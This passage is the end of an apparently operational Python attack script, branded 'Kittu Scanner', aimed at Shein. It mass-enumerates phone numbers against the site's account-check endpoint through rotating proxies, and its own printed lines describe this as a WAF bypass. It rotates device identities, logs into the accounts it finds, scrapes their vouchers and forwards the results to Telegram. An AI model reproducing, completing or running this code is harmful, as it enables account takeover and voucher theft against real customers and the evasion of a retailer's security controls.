        await asyncio.gather(
            *[retry_single(phone, token) for phone in batch],
            return_exceptions=True
        )

        await asyncio.sleep(1)

# ================= MONITOR =================
async def monitor(engine: SheinEngine):
    while True:
        await asyncio.sleep(0.5)
        elapsed = time.time() - engine.start_time
        if elapsed <= 0: continue
        rpm      = int(engine.total_scans / (elapsed / 60))
        dead_px  = len(DEAD_PROXIES)
        live_px  = max(0, len(PROXY_LIST) - dead_px)
        px_stat  = f"{GREEN}ON{GREY}({live_px}✅/{dead_px}💀)" if PROXY_ENABLED else f"{RED}OFF{GREY}"
        with retry_lock:
            rq = len(retry_queue)
        with cluster_lock:
            cq = len(cluster_queue)
        sys.stdout.write(
            f"\r{BOLD}{CYAN}[SCANNER]{GREY} "
            f"{WHITE}B:{engine.batch_num}{GREY}| "
            f"{WHITE}Scan:{engine.total_scans}{GREY}| "
            f"{GREEN}Hits:{engine.total_hits}(R:{engine.retry_hits}){GREY}| "
            f"{MAGENTA}V:{engine.total_vouchers} ✅{engine.total_filtered}{GREY}| "
            f"{GREEN}TG:{engine.tg_sent}{GREY}| "
            f"{YELLOW}RPM:{rpm}{GREY}| "
            f"{CYAN}CQ:{cq} RQ:{rq}{GREY}| "
            f"{MAGENTA}HRQ:{len(engine.hit_retry_pending)}(✓{engine.hit_retry_count}){GREY}| "
            f"{RED}E:{engine.total_errors} LF:{engine.login_fails} SF:{engine.scrape_fails}{GREY}| "
            f"Px:{px_stat}{GREY}| "
            f"{WHITE}{engine.current_mode}"
            f"{RESET}   "
        )
        sys.stdout.flush()

# ================= MAIN =================
async def main():
    os.system('cls' if os.name == 'nt' else 'clear')
    print(f"{CYAN}{BOLD}")
    print(r"""
   __ __ ____ ______  ______  __  __   _____ ______ ___    _   __ _   __ ______ ____ 
  / //_//  _//_  __/ /_  __/ / / / /  / ___// ____//   |  / | / // | / // ____// __ \
 / ,<   / /   / /     / /   / / / /   \__ \/ /    / /| | /  |/ //  |/ // __/  / /_/ /
/ /| |_/ /   / /     / /   / /_/ /   ___/ / /___ / ___ |/ /|  // /|  // /___ / _, _/ 
/_/ |_/___/  /_/     /_/    \____/   /____/\____//_/  |_/_/ |_//_/ |_//_____//_/ |_|  
    """)
    print(f"{YELLOW}              >> DEVELOPED BY: @kittu2141 <<{RESET}")
    print(f"{GREEN}  >> PHP-STYLE: HTTP/2 + Device Rotation + Dual-Worker <<{RESET}\n")

    load_proxies()
    engine = SheinEngine()
    print(f"{GREEN}[✓] {len(DEVICE_BRANDS)} devices loaded{RESET}")
    print(f"{GREEN}[✓] Scan (accountCheck): PROXY se — WAF bypass{RESET}")
    print(f"{GREEN}[✓] Login + Scrape (hit): DIRECT — no proxy{RESET}")
    print(f"{GREEN}[✓] Telegram:             DIRECT — no proxy{RESET}")
    print(f"{GREEN}[✓] Retry worker: 5×direct + 3×proxy + 1×direct → wapas queue{RESET}\n")

    connector = aiohttp.TCPConnector(limit=1000, ssl=False, ttl_dns_cache=300)

    async with aiohttp.ClientSession(connector=connector) as session:
        asyncio.create_task(monitor(engine))
        asyncio.create_task(retry_worker(engine, session))   # ← scan fail retry
        asyncio.create_task(hit_retry_worker(engine))        # ← login/scrape fail retry

        while True:
            if time.time() < engine.pause_until:
                await asyncio.sleep(1)
                continue

            token = await asyncio.get_event_loop().run_in_executor(
                engine.executor, engine.get_guest_token
            )
            if not token:
                print(f"\n{RED}[!] Token failed, retry in 5s...{RESET}")
                await asyncio.sleep(5)
                continue

            engine.batch_num += 1
            numbers, mode = get_smart_batch(BATCH_SIZE)
            engine.current_mode = mode

            try:
                hits = await engine.mass_scan_batch(session, token, numbers)

                if engine.batch_num % 5 == 0:
                    elapsed = time.time() - engine.start_time
                    with prefix_lock:
                        top3 = sorted(prefix_hits.items(), key=lambda x: x[1], reverse=True)[:3]
                    top_str = ' | '.join(f'{p}:{h}' for p,h in top3) if top3 else 'N/A'
                    print(f"\n{YELLOW}  📊 {elapsed/60:.1f}min | Top: {top_str}{RESET}")

                for hit_tuple in hits:
                    phone, enc_id = hit_tuple[0], hit_tuple[1]
                    source = hit_tuple[2] if len(hit_tuple) > 2 else "SCAN"
                    print(f"\n{GREEN}[+] HIT: {phone} [{source}]{RESET}")
                    engine.total_hits += 1
                    add_cluster(phone, spread=150)
                    try:
                        await asyncio.wait_for(
                            asyncio.get_event_loop().run_in_executor(
                                engine.executor,
                                lambda p=phone, e=enc_id: engine.process_hit(p, e, source, engine)
                            ),
                            timeout=60.0
                        )
                    except asyncio.TimeoutError:
                        print(f"{RED}[!] Hit timeout (60s) — {phone}{RESET}")
                    except Exception as ex:
                        print(f"{RED}[!] Hit error: {ex}{RESET}")

            except Exception as ex:
                print(f"\n{RED}[!] Batch error: {ex}{RESET}")

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print(f"\n{YELLOW}[!] Scanner stopped.{RESET}")
